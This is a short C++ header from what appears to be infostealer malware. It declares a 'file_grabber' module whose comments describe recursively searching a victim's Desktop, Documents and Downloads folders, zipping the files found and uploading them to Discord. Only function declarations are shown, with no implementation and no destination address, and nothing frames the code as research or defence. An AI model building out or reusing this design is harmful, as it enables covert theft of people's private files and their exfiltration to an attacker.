#pragma once

#include <string>
#include <vector>

namespace file_grabber {

// Search for specific files in Desktop, Documents, and Downloads
void collect_files_recursive(const std::string& path, std::vector<std::string>& found_files, int depth = 0);

// Main function to grab files, zip them, and upload to Discord
void grab_files();

} // namespace file_grabber
